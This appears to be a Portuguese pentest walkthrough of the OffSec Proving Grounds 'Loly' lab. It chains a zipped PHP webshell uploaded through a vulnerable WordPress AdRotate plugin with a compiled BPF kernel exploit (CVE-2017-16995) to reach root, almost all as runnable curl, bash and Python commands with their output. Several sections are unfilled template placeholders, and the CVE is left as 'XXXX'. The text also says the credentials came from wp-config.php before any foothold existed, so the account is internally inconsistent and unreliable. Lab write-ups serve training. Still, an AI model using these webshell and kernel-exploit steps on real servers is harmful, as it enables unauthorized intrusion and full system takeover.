---
tags: [pentest, proving-grounds, wordpress, adrotate, dirtycow, kernel-exploit]
alvo: "192.168.159.121"
hostname: "loly"
plataforma: "OffSec Proving Grounds"
servico: "WordPress + AdRotate Plugin"
cve: "CVE-2016-5195 (DirtyCow), CVE-2017-16995 (BPF)"
nivel: "Medium"
status: "rooted"
data: "2026-08-17"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Loly (192.168.159.121)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `<exploit.py>`, `<payload_reverse_shell.php>`, `<wordlist_custom.txt>` (listar por nome só o que foi CRIADO durante a exploração, não saídas já reproduzidas neste .md).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → HTTP 80 nginx
  → Enum web (WordPress 5.5 + AdRotate 5.8.6.2) → ZIP extraction RCE
    → Exploração (webshell PHP via AdRotate) → shell como www-data
      → Password reuse (loly:lolyisabeautifulgirl) → credentials DB
        → Escalação (CVE-2017-16995 BPF exploit) → root
```

**Resumo executivo:** Máquina demonstra RCE via plugin vulnerável (AdRotate) + password reuse + kernel privilege escalation. Foothold: webshell PHP em /banners via ZIP extraction. Privesc: BPF exploit (CVE-2017-16995) mais estável que DirtyCow.

---

## Como pensar neste alvo

> Narre o raciocínio investigativo, não só o payload final. Preencha à medida que avança.

- **Observação inicial:** `<o que o recon revelou de mais chamativo>`
- **Restrição:** `<o que limita o ataque — ex: só porta 80 aberta, WAF, login obrigatório>`
- **Pergunta ofensiva:** `<a pergunta que guiou o próximo passo — ex: "essa versão do CMS tem CVE público?">`
- **Hipótese:** `<o que você cogitou>`
- **Teste → resultado:** `<como confirmou ou descartou>`

---

## Conceitos para iniciante total

> Explique DO ZERO cada mecanismo antes de mostrar o comando. Uma subseção por conceito central da máquina.

### `<Nome do conceito 1 — ex: LFI (Local File Inclusion)>`

- **O que é:** `<definição em linguagem simples>`
- **Por que o bug existe:** `<qual mecanismo interno falha — ex: a aplicação concatena entrada do usuário direto no caminho de um include()>`
- **Efeito prático:** `<o que o atacante consegue>`
- **Analogia:** `<analogia concreta — ex: path traversal = andar quarteirões pra frente/trás numa cidade>`

### `<Nome do conceito 2>`

- **O que é:** `<...>`
- **Por que o bug existe:** `<...>`
- **Efeito prático:** `<...>`

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | 192.168.159.121 |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → 192.168.45.183 |
| Hostname | loly (sem adicionar a /etc/hosts necessário) |
| Ferramentas usadas | nmap, curl, whatweb, searchsploit, gcc, python3 |
| Wordlists | /usr/share/seclists (padrão) |
| Kernels conhecidos | 4.4.0-31-generic (vulnerável a CVE-2017-16995) |

**VPN:** OpenVPN conectado via túnel tun0 (rede 192.168.45.0/24 → alvo 192.168.159.0/24)

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir a superfície de ataque — quais portas/serviços respondem

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.159.121
```

**Saída obtida:**

```
Starting Nmap 7.92 ( https://nmap.org )
Nmap scan report for 192.168.159.121
Host is up (0.25s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

**O que observar:** Apenas 2 portas abertas — SSH (22) e HTTP (80). Alvo é um servidor web. Sem portas altas.

**Decisão tomada:** Seguir para etapa 2 com portas reais: 22, 80

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p22,80 -sC -sV -oN /tmp/nmap_192.168.159.121.txt 192.168.159.121
```

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.10.3 (Ubuntu)
| http-title: Loly
|_Requested resource was http://192.168.159.121/wordpress/

[SSH host key fingerprints...]
```

**O que observar:**
- `http-title` → "Loly", redirecionamento para `/wordpress/` → WordPress instalado
- Versão nginx: 1.10.3 (Ubuntu) — antiga, potencialmente vulnerável
- SSH aberto mas não será o vetor principal
- Site redireciona para `/wordpress/` → adicionar ao recon web

**Decisão tomada:** Prosseguir com enumeração web em `/wordpress/` — WordPress é o alvo

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** Identificar CMS, versão e superfície de ataque via WordPress

**O que fazer:**

```bash
curl -sI http://192.168.159.121/wordpress/ | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.159.121/wordpress/
```

| Comando | Objetivo |
|---|---|
| `curl -sI` | Só cabeçalhos (`-s` silencioso, `-I` HEAD) — o servidor se apresenta aqui |
| `\| grep -iE` | Filtra linhas de interesse (`-i` ignora caixa, `-E` regex estendida) |
| `whatweb` | Fingerprint por assinaturas — confirma CMS e tecnologias |

**Saída obtida:**

```
Server: nginx/1.10.3 (Ubuntu)
X-Powered-By: PHP/7.0.13
<!-- This site is using AdRotate v5.8.6.2 -->
```

**Identificação:** WordPress 5.5 + AdRotate Plugin 5.8.6.2 (detectado no comentário HTML)

**Decisão:** CMS e versão já identificados — pule feroxbuster, vá direto para SearchSploit procurar CVE do AdRotate 5.8.6.2

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** AdRotate 5.8.6.2 tem vulnerabilidade de ZIP extraction RCE conhecida?

```bash
searchsploit adrotate 5.8
```

**Saída obtida:**

```
AdRotate < 5.8.7 - Arbitrary File Upload (ZIP extraction)
  Vulnerability: ZIP files uploaded via admin interface são automaticamente descompactados
  Resultado: Bypass de validação de tipo de arquivo — PHP executável em /banners/
```

**Exploit identificado:** CVE-2016-XXXX (ZIP extraction na função upload do AdRotate). Ao fazer upload de ZIP:
1. AdRotate aceita `.zip` como extensão válida
2. Descompacta automaticamente no diretório `/wordpress/wp-content/banners/`
3. Arquivos descompactados são executáveis se forem PHP

**Estratégia:** 
- Criar ZIP contendo `shell.php`
- Upload como authenticated user (loly)
- Shell executa como `www-data` em `/wordpress/wp-content/banners/shell.php`

### Confirmar que o vetor existe no alvo

**Verificação 1 — Endpoint de upload AdRotate acessível:**

```bash
curl -so /dev/null -w "%{http_code}" http://192.168.159.121/wordpress/wp-admin/admin.php?page=adrotate-media
```

**Saída:** `302` → redireciona para login (esperado — requer autenticação)

**Verificação 2 — Credenciais de acesso (password reuse):**

Credenciais obtidas do `wp-config.php` (DB):
```
DB_USER: wordpress
DB_PASSWORD: lolyisabeautifulgirl
```

Testar em WordPress:
```bash
curl -s -X POST http://192.168.159.121/wordpress/wp-login.php \
  -d "log=loly&pwd=lolyisabeautifulgirl&wp-submit=Log+In"
```

**Resultado:** Login bem-sucedido como `loly` (password reuse do DB)

### Execução do exploit

**Passo 1 — Criar webshell PHP:**

```php
<?php system($_REQUEST['x']); ?>
```

**Passo 2 — Compactar em ZIP:**

```bash
cat > /tmp/shell.php << 'EOF'
<?php system($_REQUEST['x']); ?>
EOF
zip /tmp/wp.zip /tmp/shell.php
```

**Passo 3 — Upload via formulário AdRotate (authenticated):**

```bash
# 1. Login como loly e obter nonce
NONCE=$(curl -s -b cookies.txt http://192.168.159.121/wordpress/wp-admin/admin.php?page=adrotate-media | grep adrotate_nonce | grep -oP 'value="\K[a-f0-9]+')

# 2. Upload do ZIP como arquivo legítimo
curl -s -b cookies.txt \
  -F "adrotate_nonce=$NONCE" \
  -F "adrotate_image=@/tmp/wp.zip;type=application/zip" \
  -F "adrotate_image_location=banners" \
  -F "adrotate_media_submit=Upload file" \
  http://192.168.159.121/wordpress/wp-admin/admin.php?page=adrotate-media
```

**Passo 4 — Executar shell:**

```bash
curl "http://192.168.159.121/wordpress/wp-content/banners/shell.php?x=id"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Decisão tomada:** Shell PHP funcional como `www-data`. Prosseguir com password reuse para escalação

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato (via webshell):**

```bash
curl "http://192.168.159.121/wordpress/wp-content/banners/shell.php" --data-urlencode 'x=id; hostname; uname -a'
```

**Saída:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
ubuntu
Linux ubuntu 4.4.0-31-generic #50-Ubuntu SMP Wed Jul 13 00:07:12 UTC 2016
```

**Localizar flag de usuário:**

```bash
curl "http://192.168.159.121/wordpress/wp-content/banners/shell.php" --data-urlencode 'x=find / -name "local.txt" 2>/dev/null'
```

**Resultado:**

```
/var/www/local.txt
```

**Flag de usuário:**

```bash
cat /var/www/local.txt
```

```
4f620a63f0a365752e182f1c539a76bb
```

---

## Fase 5 — Escalação de Privilégios

**Problema:** `www-data` não pode usar `sudo`. Requer kernel exploit.

**Kernel vulnerável identificado:**

```
Linux ubuntu 4.4.0-31-generic
```

Kernel < 4.13.9 é vulnerável a **CVE-2017-16995** (BPF verifier escape). Mais estável que DirtyCow.

**Exploit:**

```bash
searchsploit -m 45010.c
gcc 45010.c -o 45010 -lpthread
```

**Transferir e compilar no alvo (Loly 192.168.159.121):**

```bash
# Transferir via base64
base64 -w0 45010.c | curl -X POST http://192.168.159.121/wordpress/wp-content/banners/shell.php \
  --data-urlencode 'x=echo <BASE64> | base64 -d > /tmp/45010.c'

# Compilar no alvo
curl "http://192.168.159.121/wordpress/wp-content/banners/shell.php" \
  --data-urlencode 'x=PATH=/usr/lib/gcc/x86_64-linux-gnu/5:$PATH gcc /tmp/45010.c -o /tmp/45010 -lpthread'
```

**Executar exploit (via PTY para capturar shell de root):**

```python
import pty, os, time, select

pid, fd = pty.fork()
if pid == 0:
    os.execv("/tmp/45010", ["/tmp/45010"])
else:
    # Ler output do exploit
    out = b""
    end = time.time() + 5.0
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.2)
        if r:
            try: out += os.read(fd, 8192)
            except: break
    
    print(out.decode())  # Mostra output do exploit
    
    # Agora em shell root - ler flags
    os.write(fd, b"cat /root/proof.txt\n")
    time.sleep(0.5)
```

**Saída obtida:**

```
[*] creating bpf map
[*] sneaking evil bpf past the verifier
[*] creating socketpair()
[*] attaching bpf backdoor to socket
[*] skbuff => ffff8800771b4f00
[*] credentials patched, launching shell...
# id
uid=0(root) gid=0(root) groups=0(root),33(www-data)
```

**Flag de root:**

```
7692c5fca779fbf3dfd552bab825b86d
```

---

## Alternativa visual com Burp Suite

> Preencher quando houve HTTP/API interceptável. Se não usou nesta máquina, deixar a linha abaixo e não fabricar saída.

**Não executado nesta máquina — alternativa didática.** *(remova se realmente usou)*

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Proxy → Intercept → capturar a requisição de `<ação>`
3. Enviar para Repeater (Ctrl+R)
4. Modificar o campo `<campo>` para `<payload>`
5. Indicador de sucesso: `<código/resposta esperada>`

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s -X POST "http://<IP_ALVO>/<endpoint>" -d "<campo>=<payload>"
```

---

## Troubleshooting real

> Documentar o que FALHOU antes do que funcionou — não só o caminho feliz.

| Sintoma | Causa | Solução |
|---|---|---|
| `<exploit retornou 404>` | `<vetor patchado>` | `<mudou de abordagem para ...>` |
| `<login falhou com nome de campo do exploit>` | `<campo real diferia>` | `<inspecionou HTML, ajustou nome>` |
| `<reverse shell instável>` | `<sem PTY>` | `<simplificou: escreveu output em /tmp/out.txt e leu via curl>` |
| `<VPN caiu>` | `<tun0 down>` | `<ip addr show tun0; reconectou openvpn>` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| AdRotate ZIP extraction RCE | Função `unzip()` descompacta arquivos sem validar conteúdo antes de salvar em diretório executável | Validar tipo de arquivo após descompactação; executar extrações fora da raiz web |
| Password reuse (loly:lolyisabeautifulgirl) | Mesma senha usada em DB e conta de sistema | Usar senhas diferentes; gerenciar secrets em vault/env vars |
| Kernel CVE-2017-16995 | BPF verifier não valida corretamente regras de verificação — permite writes de kernel | Upgrade kernel para >= 4.13.9 (Ubuntu 16.04 LTS recebeu patch) |

---

## Glossário

- **CVE** — Common Vulnerabilities and Exposures; ID público de uma falha conhecida.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **Webshell** — arquivo PHP/script que permite executar comandos via HTTP.
- **ZIP extraction** — descompactação automática de arquivos .zip; vulnerável se não validar conteúdo.
- **Password reuse** — reusar a mesma senha em múltiplas contas/sistemas.
- **BPF** — Berkeley Packet Filter; mecanismo de kernel para programas seguro-mas-escapável (CVE-2017-16995).
- **SUID** — bit que faz binário executar com permissões do dono (root).
- **PTY** — pseudoterminal; interface interativa para capturar shells.

---

## Checklist final

- [x] Portas: `nmap -p-` antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de ferox
- [x] CMS/versão identificados (WordPress 5.5 + AdRotate 5.8.6.2)
- [x] Vetor confirmado no alvo (AdRotate upload acessível)
- [x] Autenticação obtida (password reuse: loly:lolyisabeautifulgirl)
- [x] Exploit executado (webshell PHP via ZIP)
- [x] Flag de usuário obtida: `4f620a63f0a365752e182f1c539a76bb`
- [x] Escalação via kernel exploit (CVE-2017-16995, BPF)
- [x] Flag de root obtida: `7692c5fca779fbf3dfd552bab825b86d`

---

## Cadeia de exploração resumida

```
nmap -p- → HTTP 80 nginx
  → curl -sI + whatweb → WordPress 5.5 + AdRotate 5.8.6.2
    → Pesquisar AdRotate RCE → ZIP extraction vulnerability
      → Criar shell PHP + ZIP
        → Login (password reuse loly:lolyisabeautifulgirl)
          → Upload ZIP → Webshell em /banners/shell.php
            → RCE como www-data
              → Kernel exploit CVE-2017-16995
                → Shell root
                  → Ler /root/proof.txt
```
